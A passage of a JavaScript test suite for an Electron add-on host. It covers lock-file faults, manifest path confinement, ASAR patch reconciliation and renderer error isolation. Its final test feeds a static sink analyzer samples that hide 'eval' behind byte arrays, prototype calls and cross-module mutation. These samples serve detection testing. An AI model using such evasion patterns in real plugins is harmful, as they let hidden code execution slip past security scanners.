      realpathAsync: async () => { throw new Error('RP_BOOM'); },
    };
    assert.equal((await validateAddonManifestAsync(baseManifest, { pluginsRootDir: pluginsRoot, checkFilesExist: true, fsPort: throwRpPort })).ok, false);

    // 2. fs-lock-atomic async injected fsPromises fault paths (corrupt owner.json, symlink lock, stale rename busy, identity mismatch)
    const lockPath = path.join(tmpDir, 'fault.lock');
    fs.mkdirSync(lockPath, { recursive: true });
    fs.writeFileSync(path.join(lockPath, 'owner.json'), '{not-json', 'utf8');
    const corruptLockRes = await acquireExclusiveLockDetailedAsync(lockPath, 60000, { retryDelaysMs: [5] });
    assert.equal(corruptLockRes.ok, false);
    await releaseExclusiveLockAsync(lockPath, 'any-tok');
    // Stale rename failure -> BUSY
    const past = new Date(Date.now() - 120000);
    fs.utimesSync(path.join(lockPath, 'owner.json'), past, past);
    fs.utimesSync(lockPath, past, past);
    const busyRenameFsp = {
      ...fs.promises,
      rename: async () => { const e = new Error('EBUSY'); e.code = 'EBUSY'; throw e; },
    };
    const staleRenameBusy = await acquireExclusiveLockDetailedAsync(lockPath, 2000, { retryDelaysMs: [5], fsPromises: busyRenameFsp });
    assert.equal(staleRenameBusy.ok, false);
    // Symlink lock dir rejected
    const symLockFsp = {
      ...fs.promises,
      mkdir: async () => { const e = new Error('EEXIST'); e.code = 'EEXIST'; throw e; },
      lstat: async (p, opts) => {
        if (path.resolve(String(p)) === path.resolve(lockPath)) {
          return { isSymbolicLink: () => true, isDirectory: () => false, isFile: () => false, mtimeMs: 0, dev: 1n, ino: 1n, nlink: 1n, size: 0n };
        }
        return fs.promises.lstat(p, opts);
      },
    };
    const symLockRes = await acquireExclusiveLockDetailedAsync(lockPath, 2000, { retryDelaysMs: [5], fsPromises: symLockFsp });
    assert.equal(symLockRes.ok, false);
    // Release with mismatched expectedIdentity does not delete lock
    fs.writeFileSync(path.join(lockPath, 'owner.json'), JSON.stringify({ token: 'tok-m53' }), 'utf8');
    await releaseExclusiveLockAsync(lockPath, 'tok-m53', { dir: { dev: 999999n, ino: 999999n } });
    assert.equal(fs.existsSync(lockPath), true);
    fs.rmSync(lockPath, { recursive: true, force: true });

    // 3. loadVerifiedMainHookModuleAsync additional fault paths: missing root snapshot, non-file entry (directory), require throw, and valid load
    const mhSha = snapshotPluginBundleInMemory(plugDir).bundleSha256;
    const okPolicy = { approved: { 'com.ex.m53': { mainHookBundleSha256: mhSha } } };
    const snapFail = await loadVerifiedMainHookModuleAsync(path.join(plugDir, 'hook.cjs'), path.join(tmpDir, 'no-root'), baseManifest, okPolicy, { strictTrustPolicy: true });
    assert.equal(snapFail.ok, false);
    const dirEntryRes = await loadVerifiedMainHookModuleAsync(srcDir, plugDir, baseManifest, okPolicy, { strictTrustPolicy: true });
    assert.equal(dirEntryRes.ok, false);
    assert.equal(dirEntryRes.reason, 'ERR_MAIN_HOOK_SYMLINK_FORBIDDEN');
    const loadedOk = await loadVerifiedMainHookModuleAsync(path.join(plugDir, 'hook.cjs'), plugDir, baseManifest, okPolicy, { strictTrustPolicy: true });
    assert.equal(loadedOk.ok, true);
    const loadedExports = loadedOk.exports || loadedOk.mod || loadedOk.moduleExports;
    assert.equal(typeof loadedExports.onMainReady, 'function');

    // 4. computeBundleStatVectorAsync fault branches: readdir error, CON.js unsafe name, case collision, non-regular entry
    const spec = { format: 'cjs', rootDir: 'src', entryFile: 'index.js' };
    const canonicalPath = (target) => {
      try {
        return path.resolve(fs.realpathSync(String(target))).toLowerCase();
      } catch (_err) {
        return path.resolve(String(target)).toLowerCase();
      }
    };
    const realSrc = canonicalPath(await fs.promises.realpath(srcDir));
    const origReaddir = fs.promises.readdir;
    fs.promises.readdir = async (p, opts) => {
      if (canonicalPath(p) === realSrc) throw new Error('EACCES');
      return origReaddir.call(fs.promises, p, opts);
    };
    try { assert.equal(await computeBundleStatVectorAsync(plugDir, spec), null); } finally { fs.promises.readdir = origReaddir; }
    fs.promises.readdir = async (p, opts) => {
      if (canonicalPath(p) === realSrc) return [{ name: 'CON.js', isSymbolicLink: () => false }];
      return origReaddir.call(fs.promises, p, opts);
    };
    try { assert.equal(await computeBundleStatVectorAsync(plugDir, spec), null); } finally { fs.promises.readdir = origReaddir; }
    fs.promises.readdir = async (p, opts) => {
      if (canonicalPath(p) === realSrc) return [{ name: 'A.js', isSymbolicLink: () => false }, { name: 'a.js', isSymbolicLink: () => false }];
      return origReaddir.call(fs.promises, p, opts);
    };
    try { assert.equal(await computeBundleStatVectorAsync(plugDir, spec), null); } finally { fs.promises.readdir = origReaddir; }
    const origLstat = fs.promises.lstat;
    const realIdx = canonicalPath(await fs.promises.realpath(path.join(srcDir, 'index.js')));
    fs.promises.lstat = async (p, opts) => {
      if (canonicalPath(p) === realIdx) {
        return { dev: 1n, ino: 1n, nlink: 1n, size: 1n, mtimeNs: 1n, ctimeNs: 1n, isSymbolicLink: () => false, isDirectory: () => false, isFile: () => false };
      }
      return origLstat.call(fs.promises, p, opts);
    };
    try { assert.equal(await computeBundleStatVectorAsync(plugDir, spec), null); } finally { fs.promises.lstat = origLstat; }

    // 5. update-reconciler runDetachedHandoffReconcile: cancel file path + ready ASAR patch & relaunch path
    const asarDir = path.join(tmpDir, 'app', 'resources');
    const asarSrcDir = path.join(tmpDir, 'asar-src');
    fs.mkdirSync(asarDir, { recursive: true });
    fs.mkdirSync(path.join(asarSrcDir, 'out'), { recursive: true });
    fs.writeFileSync(path.join(asarSrcDir, 'package.json'), JSON.stringify({ name: 'demo', version: '2.0.0' }), 'utf8');
    fs.writeFileSync(path.join(asarSrcDir, 'out', 'main.js'), 'console.log("ok");\n', 'utf8');
    const asarPath = path.join(asarDir, 'app.asar');
    await electronAsar.createPackage(asarSrcDir, asarPath);
    const ackPath = path.join(tmpDir, 'handoff.ack');
    fs.writeFileSync(`${ackPath}.cancel`, 'cancel', 'utf8');
    const ctxRec = { paths: { ASAR_PATH: asarPath, HOST_DATA_DIR: tmpDir, APP_EXECUTABLE_PATH: process.execPath }, activeProfile: { updateSurvival: { resolveDetectOnly: () => false } } };
    const cancelledRes = await runDetachedHandoffReconcile(
      ctxRec,
      { diagnoseHost: () => ({ asarExists: true, updatedUnpatched: true, hostInstalled: false }), installHost: () => ({ ok: true }) },
      { parentPid: 99999999, isPidAliveFn: () => false, ackFilePath: ackPath, pollIntervalMs: 10, waitTimeoutMs: 200, sleepFn: async () => {} }
    );
    assert.equal(cancelledRes.cancelled, true);

    let launched = 0;
    const okHandoff = await runDetachedHandoffReconcile(
      ctxRec,
      {
        diagnoseHost: () => ({ asarExists: true, updatedUnpatched: true, hostInstalled: false, status: 'UPDATED_UNPATCHED', asarSha256: 'a'.repeat(64), appVersion: '2.0.0' }),
        installHost: () => ({ ok: true, reason: 'INSTALLED' }),
      },
      {
        parentPid: 99999999,
        isPidAliveFn: () => false,
        ackFilePath: ackPath,
        relaunch: true,
        pollIntervalMs: 5,
        waitTimeoutMs: 500,
        sleepFn: async () => {},
        spawnFn: () => { launched += 1; return { unref() {} }; },
      }
    );
    assert.equal(okHandoff.ok, true);
    assert.equal(okHandoff.reconcile.action, 'REPATCHED');
    assert.equal(launched, 1);

    // 6. Renderer onError / reportNonFatal callback isolation (including throwing onError fallback)
    const statusErrs = [];
    const badTheme = {
      getSnapshot: () => ({ mode: 'dark' }),
      buildTokenCss: () => '',
      createThemeHandle: () => ({ onDidChange: () => { throw new Error('THEME_SUB_BOOM'); } }),
      onLocaleDidChange: () => { throw new Error('LOCALE_BOOM'); },
    };
    const makeFakeNode = () => {
      const n = {
        children: [],
        childNodes: [],
        style: {},
        textContent: '',
        className: '',
        setAttribute() {},
        getAttribute() { return null; },
        removeAttribute() {},
        appendChild(c) { n.children.push(c); n.childNodes.push(c); return c; },
        replaceChildren(...args) { n.children.length = 0; n.childNodes.length = 0; for (const a of args) { n.children.push(a); n.childNodes.push(a); } },
        remove() {},
        addEventListener() {},
        removeEventListener() {},
        querySelectorAll: () => [],
        querySelector: () => null,
        attachShadow: () => makeFakeNode(),
      };
      return n;
    };
    const fakeBar = makeFakeNode();
    const fakeDoc = {
      head: fakeBar,
      body: fakeBar,
      createElement: () => makeFakeNode(),
      querySelector: () => null,
      querySelectorAll: () => [],
    };
    const sReg1 = createStatusItemRegistry(fakeDoc, {}, { surface: 'remote-web', themeAndI18n: badTheme, onError: (l, e) => statusErrs.push(`${l}:${e.message}`) });
    sReg1.registerStatusItem('com.ex.b53', { id: 'item1', text: 'ok', onClick: () => { throw new Error('CLICK_BOOM'); } });
    assert.doesNotThrow(() => sReg1.invokeStatusItem('com.ex.b53', 'item1'));
    assert.ok(statusErrs.some((s) => s.includes('CLICK_BOOM')));
    sReg1.dispose();
    const sReg2 = createStatusItemRegistry(fakeDoc, {}, { surface: 'remote-web', themeAndI18n: badTheme, onError: () => { throw new Error('SINK_BOOM'); } });
    sReg2.registerStatusItem('com.ex.b53', { id: 'item2', text: 'ok', onClick: () => {} });
    sReg2.dispose();
    assert.ok(statusErrs.length >= 1);

    const actErrs = [];
    const aReg1 = createSectionActionRegistry(fakeDoc, {}, { uiSectionTargets: { header: { containerSelectors: ['.hdr'] } }, themeAndI18n: badTheme, onError: (l, e) => actErrs.push(`${l}:${e.message}`) });
    aReg1.registerSectionAction('com.ex.b53', { id: 'act1', target: 'header', label: 'A', getLabel: () => { throw new Error('ACT_LABEL_BOOM'); }, onClick: () => {} });
    aReg1.syncDomNow();
    aReg1.dispose();
    const aReg2 = createSectionActionRegistry(fakeDoc, {}, { uiSectionTargets: { header: { containerSelectors: ['.hdr'] } }, themeAndI18n: badTheme, onError: (l, e) => { throw new Error('ACT_SINK_BOOM'); } });
    aReg2.registerSectionAction('com.ex.b53', { id: 'act2', target: 'header', label: 'B', getLabel: () => { throw new Error('ACT_LABEL_BOOM2'); }, onClick: () => {} });
    aReg2.syncDomNow();
    aReg2.dispose();
    assert.ok(actErrs.length >= 1);

    const ctxErrs = [];
    const disposers = [];
    const ctxV3 = createAddonContextV3({
      pluginMeta: { pluginId: 'com.ex.c53', trustLevel: 'restricted', capabilities: ['renderer'] },
      doc: fakeDoc,
      win: {},
      hostBridge: {},
      storageV3: createStorageV3(null, {}),
      themeAndI18n: { createThemeHandle: () => ({ onDidChange: () => () => {} }), createI18nHandle: () => ({ t: (k) => k }), getSnapshot: () => ({ mode: 'dark', locale: 'en' }) },
      addDisposer: (fn) => disposers.push(fn),
      assertActive: () => {},
      safeTimers: {
        setTimeout: () => 1,
        clearTimeout: () => { throw new Error('CLR_TIMEOUT_BOOM'); },
        setInterval: () => 2,
        clearInterval: () => { throw new Error('CLR_INTERVAL_BOOM'); },
      },
      onPluginError: (msg) => {
        ctxErrs.push(msg);
        if (ctxErrs.length === 1) throw new Error('PLUGIN_ERR_SINK_BOOM');
      },
    });
    const warnCapture53 = [];
    const origWarn53 = console.warn;
    console.warn = (...a) => warnCapture53.push(a.map(String).join(' '));
    try {
      ctxV3.lifecycle.setTimeout(() => {}, 100);
      ctxV3.lifecycle.setInterval(() => {}, 100);
      for (const d of disposers) d();
    } finally {
      console.warn = origWarn53;
    }
    assert.ok(ctxV3 && disposers.length >= 2);
    assert.equal(ctxErrs.length, 0, 'timer disposal clear errors are logged to console.warn without polluting onPluginError');
    // Live console.warn hijacking must NOT intercept boot-captured reportSafeWarn diagnostics
    assert.equal(warnCapture53.length, 0);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-54: async lock recovery/rollback, ASAR patch readiness guards, and renderer dispose fault isolation', async () => {
  const { LOCK_ERROR_CODES } = require('../../src/core/domain-enums');
  const {
    acquireExclusiveLockDetailedAsync,
    releaseExclusiveLockAsync,
  } = require('../../src/adapters/fs-lock-atomic');
  const {
    runDetachedHandoffReconcile,
    spawnAppDetachedAsync,
  } = require('../../src/adapters/electron/update-reconciler');
  const { createStatusItemRegistry } = require('../../src/runtime/renderer/status-item-registry');
  const { createAddonContextV3 } = require('../../src/runtime/renderer/context-v3');
  const electronAsar = require('@electron/asar');

  const tmpDir = makeTempDir('extenra-v600-54-');
  try {
    // 1. Async lock: missing path, unsafe path, active & stale legacy file lock, stale dir reclaim, owner write failure rollback
    assert.equal((await acquireExclusiveLockDetailedAsync('')).code, LOCK_ERROR_CODES.PATH_MISSING);
    assert.equal((await acquireExclusiveLockDetailedAsync(path.join(tmpDir, 'bad\0lock'))).code, LOCK_ERROR_CODES.FS_ERROR);

    // Legacy file lock: fresh -> LOCK_BUSY, stale -> auto-unlink and acquire
    const legacyLock = path.join(tmpDir, 'legacy.lock');
    fs.writeFileSync(legacyLock, 'legacy', 'utf8');
    const busyLegacy = await acquireExclusiveLockDetailedAsync(legacyLock, 60000, { retryDelaysMs: [] });
    assert.equal(busyLegacy.ok, false);
    assert.equal(busyLegacy.code, LOCK_ERROR_CODES.LOCK_BUSY);

    const past = new Date(Date.now() - 120000);
    fs.utimesSync(legacyLock, past, past);
    const acquiredLegacy = await acquireExclusiveLockDetailedAsync(legacyLock, 2000, { retryDelaysMs: [] });
    assert.equal(acquiredLegacy.ok, true);
    await releaseExclusiveLockAsync(legacyLock, 'wrong-token');
    await releaseExclusiveLockAsync(path.join(tmpDir, 'other.lock'), acquiredLegacy.token);
    await releaseExclusiveLockAsync(legacyLock, acquiredLegacy.token);
    assert.equal(fs.existsSync(legacyLock), false);

    // Stale directory lock atomic reclaim
    const staleDirLock = path.join(tmpDir, 'stale-dir.lock');
    fs.mkdirSync(staleDirLock);
    fs.writeFileSync(path.join(staleDirLock, 'owner.json'), JSON.stringify({ token: 'old-holder' }), 'utf8');
    fs.utimesSync(path.join(staleDirLock, 'owner.json'), past, past);
    fs.utimesSync(staleDirLock, past, past);
    const reclaimed = await acquireExclusiveLockDetailedAsync(staleDirLock, 2000, { retryDelaysMs: [] });
    assert.equal(reclaimed.ok, true);
    await releaseExclusiveLockAsync(staleDirLock, reclaimed.token);

    // Active directory lock contention with retry backoff -> LOCK_BUSY
    const busyDirLock = path.join(tmpDir, 'busy-dir.lock');
    const firstLock = await acquireExclusiveLockDetailedAsync(busyDirLock, 60000, { retryDelaysMs: [] });
    assert.equal(firstLock.ok, true);
    const contended = await acquireExclusiveLockDetailedAsync(busyDirLock, 60000, { retryDelaysMs: [5] });
    assert.equal(contended.ok, false);
    assert.equal(contended.code, LOCK_ERROR_CODES.LOCK_BUSY);
    await releaseExclusiveLockAsync(busyDirLock, firstLock.token);

    // Sentinel non-regular entry rejected; owner.json write failure cleans up empty lock dir
    const sentinelDir = path.join(tmpDir, 'sent.lock.target');
    fs.mkdirSync(sentinelDir);
    const sentReject = await acquireExclusiveLockDetailedAsync(path.join(tmpDir, 'sent.lock'), 2000, { retryDelaysMs: [] });
    assert.equal(sentReject.ok, false);
    assert.equal(sentReject.code, LOCK_ERROR_CODES.SYMLINK_REJECTED);

    const rollbackLock = path.join(tmpDir, 'rollback.lock');
    const failOwnerFsp = {
      ...fs.promises,
      writeFile: async () => {
        const e = new Error('ENOSPC');
        e.code = 'ENOSPC';
        throw e;
      },
    };
    const ownerFail = await acquireExclusiveLockDetailedAsync(rollbackLock, 2000, {
      retryDelaysMs: [],
      fsPromises: failOwnerFsp,
    });
    assert.equal(ownerFail.ok, false);
    assert.equal(ownerFail.code, LOCK_ERROR_CODES.FS_ERROR);
    assert.equal(fs.existsSync(rollbackLock), false);

    // 2. Async ASAR reconciler: real spawn validation failures + verifyAsarReadyForPatchAsync wait reasons
    const unsafeSpawn = await spawnAppDetachedAsync(path.join(tmpDir, 'bad\0exe'));
    assert.equal(unsafeSpawn.launched, false);
    assert.equal(unsafeSpawn.reason, 'ERR_APP_EXECUTABLE_UNSAFE_PATH');

    const dirSpawn = await spawnAppDetachedAsync(tmpDir);
    assert.equal(dirSpawn.launched, false);
    assert.equal(dirSpawn.reason, 'ERR_APP_EXECUTABLE_NOT_FILE');

    const missingSpawn = await spawnAppDetachedAsync(path.join(tmpDir, 'no-such-binary.exe'));
    assert.equal(missingSpawn.launched, false);
    assert.equal(missingSpawn.reason, 'ERR_APP_EXECUTABLE_NOT_FOUND');

    const asarSrc = path.join(tmpDir, 'asar-src');
    const asarPath = path.join(tmpDir, 'app.asar');
    fs.mkdirSync(path.join(asarSrc, 'out'), { recursive: true });
    fs.writeFileSync(path.join(asarSrc, 'package.json'), JSON.stringify({ name: 'demo', version: '2.0.0' }), 'utf8');
    fs.writeFileSync(path.join(asarSrc, 'out', 'main.js'), 'console.log(1);\n', 'utf8');
    await electronAsar.createPackage(asarSrc, asarPath);
    const asarSha = require('node:crypto').hash('sha256', fs.readFileSync(asarPath), 'hex');
    const ctxRec = {
      paths: { ASAR_PATH: asarPath, HOST_DATA_DIR: tmpDir, APP_EXECUTABLE_PATH: process.execPath },
      activeProfile: { updateSurvival: { resolveDetectOnly: () => false } },
    };

    const runWithClock = (opts, extraCtx = ctxRec, diagPort) => {
      let now = 1000;
      return runDetachedHandoffReconcile(extraCtx, diagPort, {
        waitTimeoutMs: 40,
        pollIntervalMs: 5,
        nowFn: () => now,
        sleepFn: async () => { now += 10; },
        ...opts,
      });
    };

    // Unchanged SHA triggers WAITING_FOR_ASAR_CHANGE -> skips install cleanly
    let installCalls = 0;
    const sameShaRes = await runWithClock(
      { prevBundleSha: asarSha },
      ctxRec,
      { diagnoseHost: () => ({ asarExists: true, hostInstalled: false }), installHost: () => { installCalls += 1; return { ok: true }; } }
    );
    assert.equal(sameShaRes.reconcile.action, 'SKIPPED');
    assert.equal(installCalls, 0);

    // Already-patched ASAR (hostInstalled: true) triggers WAITING_FOR_UNPATCHED_ASAR -> skips install cleanly
    const alreadyPatchedRes = await runWithClock(
      {},
      ctxRec,
      { diagnoseHost: () => ({ asarExists: true, hostInstalled: true }), installHost: () => { installCalls += 1; return { ok: true }; } }
    );
    assert.equal(alreadyPatchedRes.reconcile.action, 'SKIPPED');
    assert.equal(installCalls, 0);

    // diagnoseHost throwing triggers WAITING_FOR_ASAR_DIAG then fails closed cleanly
    const diagBoomRes = await runWithClock(
      {},
      ctxRec,
      { diagnoseHost: () => { throw new Error('DIAG_BOOM'); }, installHost: () => ({ ok: true }) }
    );
    assert.equal(diagBoomRes.ok, false);
    assert.equal(diagBoomRes.reconcile.action, 'FAILED');

    // Empty / missing ASAR path fails probe cleanly without calling installHost
    const emptyAsar = path.join(tmpDir, 'empty.asar');
    fs.writeFileSync(emptyAsar, '', 'utf8');
    const emptyRes = await runWithClock(
      {},
      { ...ctxRec, paths: { ...ctxRec.paths, ASAR_PATH: emptyAsar } },
      { diagnoseHost: () => ({ asarExists: false }), installHost: () => { installCalls += 1; return { ok: true }; } }
    );
    assert.equal(emptyRes.reconcile.action, 'SKIPPED');
    assert.equal(installCalls, 0);

    // 3. Renderer fault isolation: throwing unsubscribers / removeChild / console.warn / backdrop style
    const statusErrs = [];
    const makeDomNode = (throwOnRemoveChild = false) => {
      const n = {
        children: [],
        childNodes: [],
        style: {},
        textContent: '',
        className: '',
        parentNode: null,
        setAttribute() {},
        getAttribute: () => null,
        removeAttribute() {},
        appendChild(c) {
          c.parentNode = n;
          n.children.push(c);
          n.childNodes.push(c);
          return c;
        },
        removeChild() {
          if (throwOnRemoveChild) throw new Error('REMOVE_CHILD_BOOM');
        },
        replaceChildren(...args) {
          n.children.length = 0;
          n.childNodes.length = 0;
          for (const a of args) n.appendChild(a);
        },
        remove() {},
        addEventListener() {},
        removeEventListener() {},
        querySelectorAll: () => [],
        querySelector: () => null,
        attachShadow: () => makeDomNode(false),
      };
      return n;
    };
    const throwingRoot = makeDomNode(true);
    const fakeDoc = {
      head: throwingRoot,
      body: throwingRoot,
      documentElement: throwingRoot,
      createElement: () => makeDomNode(false),
      querySelector: () => null,
      querySelectorAll: () => [],
    };
    let localeListener = null;
    const throwingUnsubTheme = {
      getSnapshot: () => ({ mode: 'dark', locale: 'en' }),
      buildTokenCss: () => '',
      createThemeHandle: () => ({ onDidChange: () => () => { throw new Error('UNSUB_THEME_BOOM'); } }),
      createI18nHandle: () => ({ t: (k) => k }),
      onLocaleDidChange: (cb) => {
        localeListener = cb;
        return () => { throw new Error('UNSUB_LOCALE_BOOM'); };
      },
    };
    const sReg = createStatusItemRegistry(fakeDoc, {}, {
      surface: 'remote-web',
      themeAndI18n: throwingUnsubTheme,
      onError: (ctxName) => statusErrs.push(ctxName),
    });
    let labelCalls = 0;
    sReg.registerStatusItem('com.ex.s54', {
      id: 'it1',
      label: 'hello',
      getLabel: () => {
        labelCalls += 1;
        if (labelCalls > 1) throw new Error('LOCALE_LABEL_BOOM');
        return 'hello';
      },
      onClick: () => {},
    });
    if (typeof localeListener === 'function') localeListener();
    sReg.dispose();
    assert.ok(statusErrs.includes('dispose_unsub_theme_failed'));
    assert.ok(statusErrs.includes('dispose_unsub_locale_failed'));
    assert.ok(statusErrs.includes('dispose_remove_fallback_host_failed'));

    // Context V3: throwing console.warn + modal backdrop creation failure + throwing plugin callback
    const origWarn = console.warn;
    console.warn = () => { throw new Error('CONSOLE_WARN_LOCKED'); };
    try {
      const badStyleDoc = {
        head: { querySelector: () => null, appendChild: () => { throw new Error('APPEND_STYLE_BOOM'); } },
        body: makeDomNode(false),
        createElement: () => makeDomNode(false),
        querySelector: () => null,
        querySelectorAll: () => [],
      };
      const disposers = [];
      const ctxV3 = createAddonContextV3({
        pluginMeta: { pluginId: 'com.ex.c54', trustLevel: 'restricted', capabilities: ['renderer'] },
        doc: badStyleDoc,
        win: {},
        hostBridge: {},
        storageV3: createStorageV3(null, {}),
        themeAndI18n: throwingUnsubTheme,
        placementEngine: {
          trackElementPlacement: () => ({
            dispose: () => { throw new Error('PLACEMENT_DISPOSE_BOOM'); },
            reposition: () => {},
          }),
        },
        addDisposer: (fn) => disposers.push(fn),
        addManagedListener: () => () => { throw new Error('VIS_CLEANUP_BOOM'); },
        assertActive: () => {},
        onPluginError: () => { throw new Error('ERR_SINK_BOOM'); },
      });
      // Trigger modal backdrop style creation error + throwing getTitle + throwing el.close + late disposable store error + invalid anchor query
      const badModalDoc = {
        head: badStyleDoc.head,
        body: makeDomNode(false),
        createElement: (tag) => {
          const el = makeDomNode(false);
          if (tag === 'dialog') {
            el.open = true;
            el.close = () => { throw new Error('DIALOG_CLOSE_BOOM'); };
          }
          return el;
        },
        querySelector: () => { throw new Error('BAD_SELECTOR_BOOM'); },
        querySelectorAll: () => [],
        addEventListener() {},
        removeEventListener: () => { throw new Error('REMOVE_LISTENER_BOOM'); },
      };
      const ctxV3Errs = [];
      const ctxV3b = createAddonContextV3({
        pluginMeta: {
          pluginId: 'com.ex.c54b',
          trustLevel: 'restricted',
          capabilities: ['renderer'],
          permissions: { dom: { anchors: ['hdr'] } },
        },
        doc: badModalDoc,
        win: {},
        hostBridge: {},
        uiAnchors: { hdr: ['::invalid'] },
        storageV3: createStorageV3(null, {}),
        themeAndI18n: throwingUnsubTheme,
        placementEngine: {
          trackElementPlacement: () => ({
            dispose: () => { throw new Error('PLACEMENT_DISPOSE_BOOM'); },
            reposition: () => {},
          }),
        },
        addDisposer: (fn) => disposers.push(fn),
        addManagedListener: () => () => { throw new Error('VIS_CLEANUP_BOOM'); },
        assertActive: () => {},
        onPluginError: (msg) => {
          ctxV3Errs.push(msg);
          if (ctxV3Errs.length === 1) throw new Error('ERR_SINK_BOOM');
        },
      });
      let titleCalls = 0;
      const dlg = ctxV3b.ui.openModal({
        title: 'T',
        getTitle: () => {
          titleCalls += 1;
          if (titleCalls > 1) throw new Error('GET_TITLE_BOOM');
          return 'T';
        },
        tree: { type: 'text', text: 'ok' },
      });
      if (typeof localeListener === 'function') localeListener();
      if (dlg && typeof dlg.close === 'function') dlg.close();
      const dStore = ctxV3b.lifecycle.createDisposableStore();
      dStore.dispose();
      dStore.add(() => { throw new Error('LATE_DISPOSE_BOOM'); });
      assert.equal(ctxV3b.dom.queryAnchor('hdr'), null);
      ctxV3b.lifecycle.onVisibilityChange(() => {});
      for (const d of disposers) d();
      assert.ok(ctxV3Errs.some((m) => m.includes('disposable_store_late_dispose_failed')));
    } finally {
      console.warn = origWarn;
    }

    // 4. validateAddonManifestAsync disk confinement fault branches (missing root/entry, symlink ancestor, realpath failure)
    const { validateAddonManifestAsync } = require('../../src/core/manifest-validator');
    const pluginsRoot = path.join(tmpDir, 'plugins');
    const plugRoot = path.join(pluginsRoot, 'com.ex.mv54');
    fs.mkdirSync(plugRoot, { recursive: true });
    const baseV4 = {
      schemaVersion: 4,
      pluginId: 'com.ex.mv54',
      displayName: 'MV54',
      version: '1.0.0',
      capabilities: ['renderer'],
      compatibility: { minHostVersion: '6.0.0' },
      entry: { rendererBundle: { format: 'cjs', rootDir: 'src', entryFile: 'index.js' } },
    };
    const fsPortReal = createNodeFileSystemPort();
    const missRootRes = await validateAddonManifestAsync(baseV4, {
      pluginsRootDir: pluginsRoot,
      checkFilesExist: true,
      fsPort: fsPortReal,
    });
    assert.equal(missRootRes.ok, false);
    assert.equal(missRootRes.reason, 'ERR_BUNDLE_ROOT_NOT_FOUND');

    fs.mkdirSync(path.join(plugRoot, 'src'), { recursive: true });
    const missEntryRes = await validateAddonManifestAsync(baseV4, {
      pluginsRootDir: pluginsRoot,
      checkFilesExist: true,
      fsPort: fsPortReal,
    });
    assert.equal(missEntryRes.ok, false);
    assert.equal(missEntryRes.reason, 'ERR_BUNDLE_MODULE_NOT_FOUND');

    fs.writeFileSync(path.join(plugRoot, 'src', 'index.js'), 'module.exports = {};\n', 'utf8');
    const symRootPort = {
      ...fsPortReal,
      isSymbolicLinkAsync: async (p) => path.basename(String(p)) === 'src',
    };
    const symRootRes = await validateAddonManifestAsync(baseV4, {
      pluginsRootDir: pluginsRoot,
      checkFilesExist: true,
      fsPort: symRootPort,
    });
    assert.equal(symRootRes.ok, false);
    assert.equal(symRootRes.reason, 'ERR_BUNDLE_SYMLINK_ESCAPE');

    const symEntryPort = {
      ...fsPortReal,
      isSymbolicLinkAsync: async (p) => path.basename(String(p)) === 'index.js',
    };
    const symEntryRes = await validateAddonManifestAsync(baseV4, {
      pluginsRootDir: pluginsRoot,
      checkFilesExist: true,
      fsPort: symEntryPort,
    });
    assert.equal(symEntryRes.ok, false);
    assert.equal(symEntryRes.reason, 'ERR_BUNDLE_SYMLINK_ESCAPE');

    const realpathBoomPort = {
      ...fsPortReal,
      realpathAsync: async () => { throw new Error('EIO'); },
    };
    const rpFailRes = await validateAddonManifestAsync(baseV4, {
      pluginsRootDir: pluginsRoot,
      checkFilesExist: true,
      fsPort: realpathBoomPort,
    });
    assert.equal(rpFailRes.ok, false);
    assert.equal(rpFailRes.reason, 'ERR_ENTRY_REALPATH_FAILED');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-55: js-sink-analyzer catches TypedArray meta calls, dynamic/unresolved require, cross-module array export mutations, and globalThis overflow', () => {
  const mkGraph = (files, entryKey = 'index.js') => {
    const map = new Map();
    for (const [k, src] of Object.entries(files)) {
      map.set(k, { buf: Buffer.from(src, 'utf8') });
    }
    return analyzeModuleGraph(map, entryKey, { acorn });
  };

  // 1. TypedArray.prototype.set via .call / .apply / Reflect.apply with dynamic args
  const taCall = mkGraph({
    'index.js': `
      const b = new Uint8Array(4);
      Uint8Array.prototype.set.call(b, [101, 118, 97, 108]);
      const k = new TextDecoder().decode(b);
      globalThis[k]('1');
    `,
  });
  assert.equal(taCall.ok, false, 'Uint8Array.prototype.set.call must taint target byte array');

  const taReflectDyn = mkGraph({
    'index.js': `
      const b = new Uint8Array(4);
      const args = getExternalArgs();
      Reflect.apply(Uint8Array.prototype.set, b, args);
      const k = new TextDecoder().decode(b);
      globalThis[k]('1');
    `,
  });
  assert.equal(taReflectDyn.ok, false, 'Reflect.apply(Uint8Array.prototype.set, b, dynamicArgs) must fail closed');

  // 2. Dynamic require() and unresolved relative require() fail closed with FOLD_OVERFLOW
  const dynReq = mkGraph({
    'index.js': `
      const name = getModName();
      const m = require(name);
      globalThis[m.fn]('1');
    `,
  });
  assert.equal(dynReq.ok, false, 'dynamic require(var) must mark FOLD_OVERFLOW and fail closed');

  const missingReq = mkGraph({
    'index.js': `
      const m = require('./does-not-exist.js');
      globalThis[m.fn]('1');
    `,
  });
  assert.equal(missingReq.ok, false, 'unresolved require() target must fail closed');

  // 3. Cross-module exported array element mutation (both in-bounds index and overflow index >= 48)
  const crossArr = mkGraph({
    'store.js': 'exports.arr = ["safe"];',
    'mut.js': 'const s = require("./store.js"); s.arr[0] = "eval"; s.arr[55] = "Function";',
    'index.js': 'require("./mut.js"); const s = require("./store.js"); globalThis[s.arr[0]]("1");',
  });
  assert.equal(crossArr.ok, false, 'cross-module exported array mutation must propagate to consumer');

  const crossArrOverflow = mkGraph({
    'store.js': 'exports.arr = ["safe"];',
    'mut.js': 'const s = require("./store.js"); s.arr[55] = "eval";',
    'index.js': 'require("./mut.js"); const s = require("./store.js"); globalThis[s.arr[55]]("1");',
  });
  assert.equal(crossArrOverflow.ok, false, 'cross-module exported array overflow slot mutation must propagate');

  // 4. Cross-module globalThis dynamic key & overflow propagation
  const globalDyn = mkGraph({
    'mut.js': 'const k = getDynKey(); globalThis[k] = "eval";',
    'index.js': 'require("./mut.js"); const k2 = getOtherKey(); globalThis[globalThis[k2]]("1");',
  });
  assert.equal(globalDyn.ok, false, 'globalThis dynamic-key mutation across modules must fail closed');

  // 5. Prototype lookup via Object.getPrototypeOf([] / new Uint8Array()) and Object.create(Array.prototype)
  const protoArrCall = mkGraph({
    'index.js': `
      const a = ['safe'];
      const ap = Object.getPrototypeOf([]);
      ap.push.call(a, 'eval');
      globalThis[a[1]]('1');
    `,
  });
  assert.equal(protoArrCall.ok, false, 'Object.getPrototypeOf([]).push.call must taint target array');

